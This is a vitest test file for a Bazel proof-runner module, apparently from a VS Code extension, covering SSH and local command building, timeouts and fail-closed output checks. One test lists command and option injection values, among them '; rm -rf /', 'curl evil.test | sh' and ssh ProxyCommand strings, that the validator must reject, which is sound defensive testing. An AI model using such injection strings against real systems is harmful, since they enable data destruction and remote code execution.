import { spawnSync, type ChildProcess, type SpawnOptions } from 'node:child_process';
import { EventEmitter } from 'node:events';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { PassThrough } from 'node:stream';
import { describe, expect, it } from 'vitest';
import {
  ProofRunner,
  ProofRunnerValidationError,
  SSH_STATIC_REMOTE_COMMAND,
  buildBazelArgs,
  buildRunnerCommand,
  runProofCheck,
  validateSafeRunnerConfig,
  type SpawnFn,
} from '../src/proofRunner.js';
import { DEFAULT_RUNNER_TIMEOUT_MS, type RattleRunnerConfig } from '../src/protocol.js';

const REPO_ROOT = resolve(__dirname, '..');

function readFixture(relPath: string): string {
  return readFileSync(resolve(REPO_ROOT, 'fixtures', relPath), 'utf8');
}

function makeLocalConfig(overrides: Partial<RattleRunnerConfig> = {}): RattleRunnerConfig {
  return {
    mode: 'local',
    workspaceRoot: '/workspace/rattle-demo',
    bazelBinary: 'bazel',
    target: '//example:example.dev',
    timeoutMs: DEFAULT_RUNNER_TIMEOUT_MS,
    ...overrides,
  };
}

function makeSshConfig(overrides: Partial<RattleRunnerConfig> = {}): RattleRunnerConfig {
  return {
    mode: 'ssh',
    workspaceRoot: '/workspace/local',
    bazelBinary: 'bazel',
    target: '//example:example.dev',
    timeoutMs: DEFAULT_RUNNER_TIMEOUT_MS,
    ssh: {
      host: 'build-box.example.internal',
      user: 'builder',
      port: 2222,
      remoteWorkspaceRoot: '/srv/rattle-demo',
      identityFile: '/keys/id_ed25519',
      extraSshArgs: ['-o', 'BatchMode=yes'],
    },
    ...overrides,
  };
}

interface FakeChildControls {
  child: ChildProcess;
  stdin: PassThrough | null;
  stdout: PassThrough;
  stderr: PassThrough;
  killedSignals: Array<NodeJS.Signals | number | undefined>;
  emitClose: (code: number | null) => void;
  emitError: (err: Error) => void;
}

function createFakeChild(
  autoCloseOnKill = true,
  opts: { readonly withStdin?: boolean } = {},
): FakeChildControls {
  const emitter = new EventEmitter();
  const stdin = opts.withStdin ? new PassThrough() : null;
  const stdout = new PassThrough();
  const stderr = new PassThrough();
  const killedSignals: Array<NodeJS.Signals | number | undefined> = [];
  let closed = false;

  const child = Object.assign(emitter, {
    stdout,
    stderr,
    stdin,
    exitCode: null as number | null,
    signalCode: null as NodeJS.Signals | null,
    pid: 12345,
    kill: (signal?: NodeJS.Signals | number) => {
      killedSignals.push(signal);
      if (autoCloseOnKill && !closed) {
        closed = true;
        child.signalCode = typeof signal === 'string' ? signal : 'SIGTERM';
        queueMicrotask(() => {
          stdout.end();
          stderr.end();
          emitter.emit('close', null);
        });
      }
      return true;
    },
  });

  const emitClose = (code: number | null): void => {
    if (closed) return;
    closed = true;
    child.exitCode = code;
    stdout.end();
    stderr.end();
    emitter.emit('close', code);
  };

  const emitError = (err: Error): void => {
    if (closed) return;
    closed = true;
    emitter.emit('error', err);
  };

  return {
    child: child as unknown as ChildProcess,
    stdin,
    stdout,
    stderr,
    killedSignals,
    emitClose,
    emitError,
  };
}

describe('buildBazelArgs & buildRunnerCommand — argument structure and injection safety', () => {
  it('builds local bazel run arguments with optional --only prefix and extra flags', () => {
    const config = makeLocalConfig({
      onlyPrefix: 'midpoint',
      extraBazelArgs: ['--color=no'],
      extraDevArgs: ['--verbose'],
    });
    expect(buildBazelArgs(config)).toEqual([
      'run',
      '--color=no',
      '//example:example.dev',
      '--',
      '--only',
      'midpoint',
      '--verbose',
    ]);

    const spec = buildRunnerCommand(config);
    expect(spec.command).toBe('bazel');
    expect(spec.cwd).toBe('/workspace/rattle-demo');
    expect(spec.args).toEqual([
      'run',
      '--color=no',
      '//example:example.dev',
      '--',
      '--only',
      'midpoint',
      '--verbose',
    ]);
  });

  it('builds local bazel build arguments without -- separator', () => {
    const config = makeLocalConfig({
      target: '//example:example',
      extraBazelArgs: ['--keep_going'],
    });
    expect(buildBazelArgs(config)).toEqual(['build', '--keep_going', '//example:example']);
  });

  it('rejects onlyPrefix when action is explicitly build', () => {
    const config = makeLocalConfig({ onlyPrefix: 'midpoint' });
    const errors = validateSafeRunnerConfig(config, { action: 'build' });
    expect(errors.length).toBeGreaterThan(0);
    expect(() => buildRunnerCommand(config, { action: 'build' })).toThrow(
      ProofRunnerValidationError,
    );
  });

  it('builds SSH command with -T, -- terminator, static remote entry, and stdin payload separation', () => {
    const configA = makeSshConfig({ onlyPrefix: 'midpoint' });
    const specA = buildRunnerCommand(configA);

    expect(specA.command).toBe('ssh');
    expect(specA.args).toEqual([
      '-T',
      '-p',
      '2222',
      '-i',
      '/keys/id_ed25519',
      '-o',
      'BatchMode=yes',
      '--',
      'builder@build-box.example.internal',
      SSH_STATIC_REMOTE_COMMAND,
    ]);
    expect(specA.stdinPayload).toBe(
      ['/srv/rattle-demo', 'bazel', 'run', '//example:example.dev', '--', '--only', 'midpoint'].join(
        '\n',
      ) + '\n',
    );

    // Varying remoteWorkspaceRoot, bazelBinary, target, and flags must NOT change remote command text.
    const configB = makeSshConfig({
      bazelBinary: '/opt/bin/bazelisk',
      target: '//crates/other:other_pkg',
      extraBazelArgs: ['--color=no', '--keep_going'],
      ssh: {
        host: 'build-box.example.internal',
        user: 'builder',
        port: 2222,
        remoteWorkspaceRoot: '/srv/another_workspace/sub',
        identityFile: '/keys/id_ed25519',
        extraSshArgs: ['-o', 'BatchMode=yes'],
      },
    });
    const specB = buildRunnerCommand(configB);
    expect(specB.args).toEqual(specA.args);
    expect(specB.args[specB.args.length - 1]).toBe(SSH_STATIC_REMOTE_COMMAND);
    expect(specB.args[specB.args.length - 1]).not.toContain('/srv/another_workspace/sub');
    expect(specB.args[specB.args.length - 1]).not.toContain('//crates/other:other_pkg');
    expect(specB.stdinPayload).toBe(
      [
        '/srv/another_workspace/sub',
        '/opt/bin/bazelisk',
        'build',
        '--color=no',
        '--keep_going',
        '//crates/other:other_pkg',
      ].join('\n') + '\n',
    );
  });

  it('executes SSH_STATIC_REMOTE_COMMAND locally via /bin/sh and preserves exact argv via stdin', () => {
    const tempDir = mkdtempSync(join(tmpdir(), 'vscode-rattle-ssh-static-'));
    try {
      const fakeBazel = join(tempDir, 'fake-bazel.sh');
      writeFileSync(
        fakeBazel,
        '#!/bin/sh\npwd\nfor a in "$@"; do printf "ARG:%s\\n" "$a"; done\n',
        { mode: 0o755 },
      );

      const spec = buildRunnerCommand(
        makeSshConfig({
          bazelBinary: fakeBazel,
          target: '//crates/demo:demo.dev',
          onlyPrefix: 'midpoint',
          extraBazelArgs: ['--color=no'],
          extraDevArgs: ['--flag=value'],
          ssh: {
            host: 'linux-build-host',
            remoteWorkspaceRoot: tempDir,
          },
        }),
      );

      const remoteCmd = spec.args[spec.args.length - 1]!;
      expect(remoteCmd).toBe(SSH_STATIC_REMOTE_COMMAND);
      const res = spawnSync('/bin/sh', ['-c', remoteCmd], {
        input: spec.stdinPayload,
        encoding: 'utf8',
      });
      expect(res.status).toBe(0);
      const outLines = res.stdout.trim().split('\n');
      expect(outLines.slice(1)).toEqual([
        'ARG:run',
        'ARG:--color=no',
        'ARG://crates/demo:demo.dev',
        'ARG:--',
        'ARG:--only',
        'ARG:midpoint',
        'ARG:--flag=value',
      ]);
    } finally {
      rmSync(tempDir, { recursive: true, force: true });
    }
  });

  it('blocks command injection and option injection across all fields', () => {
    const unsafeCases: Array<RattleRunnerConfig> = [
      // Malicious Bazel target
      makeLocalConfig({ target: '//pkg:foo.dev; rm -rf /' }),
      makeLocalConfig({ target: '//pkg:foo.dev$(id)' }),
      makeLocalConfig({ target: '//../escape:foo.dev' }),
      // Malicious bazelBinary
      makeLocalConfig({ bazelBinary: 'bazel; sh' }),
      makeLocalConfig({ bazelBinary: '-oEvil' }),
      // Malicious onlyPrefix
      makeLocalConfig({ onlyPrefix: 'foo;id' }),
      makeLocalConfig({ onlyPrefix: '--inject' }),
      // Bare -- in extraBazelArgs
      makeLocalConfig({ extraBazelArgs: ['--'] }),
      // SSH host / user option injection
      makeSshConfig({
        ssh: {
          host: '-oProxyCommand=id',
          remoteWorkspaceRoot: '/srv/repo',
        },
      }),
      makeSshConfig({
        ssh: {
          host: 'build.example.internal',
          user: '-root',
          remoteWorkspaceRoot: '/srv/repo',
        },
      }),
      // SSH remoteWorkspaceRoot shell injection & traversal
      makeSshConfig({
        ssh: {
          host: 'build.example.internal',
          remoteWorkspaceRoot: '/srv/repo; curl evil.test | sh',
        },
      }),
      makeSshConfig({
        ssh: {
          host: 'build.example.internal',
          remoteWorkspaceRoot: '/srv/../../etc',
        },
      }),
      // SSH extraSshArgs ProxyCommand / LocalCommand / -F injection
      makeSshConfig({
        ssh: {
          host: 'build.example.internal',
          remoteWorkspaceRoot: '/srv/repo',
          extraSshArgs: ['-o', 'ProxyCommand=sh -c id'],
        },
      }),
      makeSshConfig({
        ssh: {
          host: 'build.example.internal',
          remoteWorkspaceRoot: '/srv/repo',
          extraSshArgs: ['-oLocalCommand=id'],
        },
      }),
      makeSshConfig({
        ssh: {
          host: 'build.example.internal',
          remoteWorkspaceRoot: '/srv/repo',
          extraSshArgs: ['-F', '/tmp/evil_ssh_config'],
        },
      }),
      // SSH extraBazelArgs / extraDevArgs shell metacharacters
      makeSshConfig({ extraBazelArgs: ['--define=x=$(whoami)'] }),
      makeSshConfig({ extraDevArgs: ['foo`id`'] }),
      // SSH identityFile leading dash
      makeSshConfig({
        ssh: {
          host: 'build.example.internal',
          remoteWorkspaceRoot: '/srv/repo',
          identityFile: '-oProxyCommand=id',
        },
      }),
    ];

    for (const badConfig of unsafeCases) {
      expect(
        () => buildRunnerCommand(badConfig),
        `Expected unsafe config to throw: ${JSON.stringify(badConfig)}`,
      ).toThrow(ProofRunnerValidationError);
    }
  });
});

describe('runProofCheck & ProofRunner — execution lifecycle', () => {
  it('invokes spawn with shell: false and parses open goals from stderr', async () => {
    let captured: { command: string; args: readonly string[]; options: SpawnOptions } | undefined;
    const fake = createFakeChild();
    const spawnImpl: SpawnFn = (command, args, options) => {
      captured = { command, args, options };
      queueMicrotask(() => {
        fake.stderr.write(readFixture('outputs/dev-open-goals.txt'));
        fake.emitClose(1);
      });
      return fake.child;
    };

    const result = await runProofCheck(makeLocalConfig({ onlyPrefix: 'midpoint' }), {
      spawnImpl,
    });

    expect(captured?.command).toBe('bazel');
    expect(captured?.options.shell).toBe(false);
    expect(captured?.args).toEqual(['run', '//example:example.dev', '--', '--only', 'midpoint']);
    expect(result.status).toBe('open-goals');
    expect(result.exitCode).toBe(1);
    expect(result.isTrial).toBe(true);
    expect(result.openGoals).toHaveLength(2);
    expect(result.openGoals[0]?.id).toBe('midpoint:overflow_add-sum');
  });

  it('reports passed status on trial pass output with exit code 0', async () => {
    const fake = createFakeChild();
    const spawnImpl: SpawnFn = () => {
      queueMicrotask(() => {
        fake.stdout.write(readFixture('outputs/dev-pass.txt'));
        fake.emitClose(0);
      });
      return fake.child;
    };

    const streamed: string[] = [];
    const result = await runProofCheck(makeLocalConfig({ onlyPrefix: 'midpoint' }), {
      spawnImpl,
      onStdout: (chunk) => streamed.push(chunk),
    });

    expect(result.status).toBe('passed');
    expect(result.exitCode).toBe(0);
    expect(result.isTrial).toBe(true);
    expect(result.openGoals).toEqual([]);
    expect(streamed.join('')).toContain('passes its trial');
  });

  it('marks non-.dev bazel build runs as isTrial: false and surfaces verdict axioms', async () => {
    const fake = createFakeChild();
    const spawnImpl: SpawnFn = () => {
      queueMicrotask(() => {
        fake.stdout.write(readFixture('outputs/verdict-axioms.txt'));
        fake.emitClose(0);
      });
      return fake.child;
    };

    const result = await runProofCheck(makeLocalConfig({ target: '//example:example' }), {
      spawnImpl,
    });

    expect(result.status).toBe('passed');
    expect(result.isTrial).toBe(false);
    expect(result.axioms).toHaveLength(2);
    expect(result.cheatWarnings).toHaveLength(2);
  });

  it('cancels an active proof check via ProofRunner.cancel() and sends SIGTERM', async () => {
    const fake = createFakeChild(true);
    const spawnImpl: SpawnFn = () => fake.child;

    const runner = new ProofRunner(spawnImpl);
    const pending = runner.run(makeLocalConfig());
    expect(runner.isRunning).toBe(true);

    expect(runner.cancel()).toBe(true);
    const result = await pending;

    expect(runner.isRunning).toBe(false);
    expect(result.status).toBe('cancelled');
    expect(fake.killedSignals).toContain('SIGTERM');
  });

  it('enforces timeout and escalates SIGTERM to SIGKILL if process ignores SIGTERM', async () => {
    const fake = createFakeChild(false);
    const spawnImpl: SpawnFn = () => fake.child;

    const promise = runProofCheck(makeLocalConfig({ timeoutMs: 1_000 }), {
      spawnImpl,
      killGraceMs: 25,
    });

    // Wait just past timeout + grace period, then close child after SIGKILL is recorded.
    await new Promise((r) => setTimeout(r, 1_080));
    expect(fake.killedSignals).toEqual(['SIGTERM', 'SIGKILL']);
    fake.emitClose(null);

    const result = await promise;
    expect(result.status).toBe('timeout');
    expect(result.diagnostics[0]?.message).toContain('timed out');
  });

  it('fails closed when output is truncated even if exit code is 0', async () => {
    const fake = createFakeChild();
    const spawnImpl: SpawnFn = () => {
      queueMicrotask(() => {
        fake.stdout.write(readFixture('outputs/dev-pass.txt') + '\n' + 'x'.repeat(500));
        fake.emitClose(0);
      });
      return fake.child;
    };

    const result = await runProofCheck(makeLocalConfig({ onlyPrefix: 'midpoint' }), {
      spawnImpl,
      maxOutputBytes: 64,
    });

    expect(result.status).toBe('error');
    expect(result.stdout).toContain('[output truncated: exceeded runner buffer limit]');
    expect(result.diagnostics.some((d) => d.message.includes('truncated'))).toBe(true);
  });

  it('fails closed when process exits 0 but reports found N errors', async () => {
    const fake = createFakeChild();
    const spawnImpl: SpawnFn = () => {
      queueMicrotask(() => {
        fake.stderr.write('found 2 errors\n');
        fake.emitClose(0);
      });
      return fake.child;
    };

    const result = await runProofCheck(makeLocalConfig({ target: '//example:example' }), {
      spawnImpl,
    });

    expect(result.status).toBe('error');
    expect(result.exitCode).toBe(0);
    expect(result.diagnostics.some((d) => d.message.includes('reported 2 error(s)'))).toBe(true);
  });

  it('requires matching trial-pass confirmation on .dev runs and rejects scope mismatches', async () => {
    // Missing trial-pass confirmation on exit 0
    const emptyFake = createFakeChild();
    const emptyResult = await runProofCheck(makeLocalConfig(), {
      spawnImpl: () => {
        queueMicrotask(() => {
          emptyFake.stdout.write('ok\n');
          emptyFake.emitClose(0);
        });
        return emptyFake.child;
      },
    });
    expect(emptyResult.status).toBe('error');
    expect(emptyResult.diagnostics.some((d) => d.message.includes('trial-pass confirmation'))).toBe(
      true,
    );

    // Requested --only max, but output confirms --only midpoint
    const mismatchFake = createFakeChild();
    const mismatchResult = await runProofCheck(makeLocalConfig({ onlyPrefix: 'max' }), {
      spawnImpl: () => {
        queueMicrotask(() => {
          mismatchFake.stdout.write(readFixture('outputs/dev-pass.txt'));
          mismatchFake.emitClose(0);
        });
        return mismatchFake.child;
      },
    });
    expect(mismatchResult.status).toBe('error');
    expect(mismatchResult.diagnostics.some((d) => d.message.includes('--only scope'))).toBe(true);

    // Valid .dev trial without --only succeeds
    const validFake = createFakeChild();
    const validResult = await runProofCheck(makeLocalConfig(), {
      spawnImpl: () => {
        queueMicrotask(() => {
          validFake.stdout.write(
            'example passes its trial. Only a build checks the rest, and gives a verdict.\n',
          );
          validFake.emitClose(0);
        });
        return validFake.child;
      },
    });
    expect(validResult.status).toBe('passed');
    expect(validResult.isTrial).toBe(true);
  });

  it('fails closed on mode contradiction when a build run emits .dev trial-pass output', async () => {
    const fake = createFakeChild();
    const result = await runProofCheck(makeLocalConfig({ target: '//example:example' }), {
      spawnImpl: () => {
        queueMicrotask(() => {
          fake.stdout.write(readFixture('outputs/dev-pass.txt'));
          fake.emitClose(0);
        });
        return fake.child;
      },
    });

    expect(result.status).toBe('error');
    expect(result.isTrial).toBe(false);
    expect(result.diagnostics.some((d) => d.message.includes('trial-pass message'))).toBe(true);
  });

  it('writes SSH parameters over stdin and fails closed if stdin pipe fails', async () => {
    let capturedStdin = '';
    let capturedOptions: SpawnOptions | undefined;
    const okFake = createFakeChild(true, { withStdin: true });
    okFake.stdin!.on('data', (chunk: Buffer) => {
      capturedStdin += chunk.toString('utf8');
    });

    const okResult = await runProofCheck(makeSshConfig({ onlyPrefix: 'midpoint' }), {
      spawnImpl: (_cmd, _args, options) => {
        capturedOptions = options;
        okFake.stdin!.once('finish', () => {
          okFake.stdout.write(readFixture('outputs/dev-pass.txt'));
          okFake.emitClose(0);
        });
        return okFake.child;
      },
    });

    expect(capturedOptions?.shell).toBe(false);
    expect(capturedOptions?.stdio).toEqual(['pipe', 'pipe', 'pipe']);
    expect(capturedStdin).toBe(
      ['/srv/rattle-demo', 'bazel', 'run', '//example:example.dev', '--', '--only', 'midpoint'].join(
        '\n',
      ) + '\n',
    );
    expect(okResult.status).toBe('passed');

    // Simulate EPIPE on stdin write
    const brokenFake = createFakeChild(true, { withStdin: true });
    const brokenStdin = brokenFake.stdin!;
    brokenStdin.end = (() => {
      queueMicrotask(() => {
        brokenStdin.emit('error', new Error('write EPIPE'));
      });
      return brokenStdin;
    }) as typeof brokenStdin.end;

    const failResult = await runProofCheck(makeSshConfig({ onlyPrefix: 'midpoint' }), {
      spawnImpl: () => brokenFake.child,
    });
    expect(failResult.status).toBe('error');
    expect(failResult.diagnostics.some((d) => d.message.includes('EPIPE'))).toBe(true);
    expect(brokenFake.killedSignals).toContain('SIGTERM');
  });

  it('surfaces spawn errors fail-closed as error status', async () => {
    const fake = createFakeChild();
    const spawnImpl: SpawnFn = () => {
      queueMicrotask(() => {
        fake.emitError(new Error('spawn bazel ENOENT'));
      });
      return fake.child;
    };

    const result = await runProofCheck(makeLocalConfig(), { spawnImpl });
    expect(result.status).toBe('error');
    expect(result.exitCode).toBeNull();
    expect(result.diagnostics[0]?.message).toContain('ENOENT');
  });

  it('preserves earlier non-zero error summary even if followed by found 0 errors', async () => {
    const fakeBuild = createFakeChild();
    const buildResult = await runProofCheck(makeLocalConfig({ target: '//example:example' }), {
      action: 'build',
      spawnImpl: () => {
        queueMicrotask(() => {
          fakeBuild.stderr.write('found 2 errors\nfound 0 errors\n');
          fakeBuild.emitClose(0);
        });
        return fakeBuild.child;
      },
    });
    expect(buildResult.status).toBe('error');
    expect(buildResult.diagnostics.some((d) => d.message.includes('2 error(s)'))).toBe(true);

    const fakeTrial = createFakeChild();
    const trialResult = await runProofCheck(makeLocalConfig({ target: '//example:example.dev' }), {
      spawnImpl: () => {
        queueMicrotask(() => {
          fakeTrial.stdout.write(
            'example passes its trial. Only a build checks the rest, and gives a verdict.\n',
          );
          fakeTrial.stderr.write('found 2 errors\nfound 0 errors\n');
          fakeTrial.emitClose(0);
        });
        return fakeTrial.child;
      },
    });
    expect(trialResult.status).toBe('error');
  });

  it('rejects trial-pass confirmation from a different crate than the requested target', async () => {
    const fake = createFakeChild();
    const result = await runProofCheck(makeLocalConfig({ target: '//example:example.dev' }), {
      spawnImpl: () => {
        queueMicrotask(() => {
          fake.stdout.write(
            'other passes its trial. Only a build checks the rest, and gives a verdict.\n',
          );
          fake.emitClose(0);
        });
        return fake.child;
      },
    });
    expect(result.status).toBe('error');
    expect(result.diagnostics.some((d) => d.message.includes('did not match requested target crate'))).toBe(
      true,
    );
  });

  it('accepts dotted --only prefixes in trial-pass and rejects them in build mode', async () => {
    const fakeTrial = createFakeChild();
    const trialResult = await runProofCheck(
      makeLocalConfig({ target: '//example:example.dev', onlyPrefix: 'part.fn' }),
      {
        spawnImpl: () => {
          queueMicrotask(() => {
            fakeTrial.stdout.write(
              'example passes its trial, given --only part.fn. Only a build checks the rest, and gives a verdict.\n',
            );
            fakeTrial.emitClose(0);
          });
          return fakeTrial.child;
        },
      },
    );
    expect(trialResult.status).toBe('passed');

    const fakeBuild = createFakeChild();
    const buildResult = await runProofCheck(makeLocalConfig({ target: '//example:example' }), {
      action: 'build',
      spawnImpl: () => {
        queueMicrotask(() => {
          fakeBuild.stdout.write(
            'example passes its trial, given --only part.fn. Only a build checks the rest, and gives a verdict.\n',
          );
          fakeBuild.emitClose(0);
        });
        return fakeBuild.child;
      },
    });
    expect(buildResult.status).toBe('error');
    expect(buildResult.diagnostics.some((d) => d.message.includes('trial-pass message'))).toBe(true);
  });

  it('escalates SIGTERM to SIGKILL when SSH stdin fails with EPIPE and child ignores SIGTERM', async () => {
    const brokenFake = createFakeChild(false, { withStdin: true });
    const brokenStdin = brokenFake.stdin!;
    brokenStdin.end = (() => {
      queueMicrotask(() => {
        brokenStdin.emit('error', new Error('write EPIPE'));
      });
      return brokenStdin;
    }) as typeof brokenStdin.end;

    const failResult = await runProofCheck(makeSshConfig({ onlyPrefix: 'midpoint' }), {
      killGraceMs: 30,
      spawnImpl: () => brokenFake.child,
    });
    expect(failResult.status).toBe('error');
    expect(brokenFake.killedSignals).toContain('SIGTERM');

    await new Promise((resolve) => setTimeout(resolve, 70));
    expect(brokenFake.killedSignals).toContain('SIGKILL');
    brokenFake.emitClose(null);
  });
});
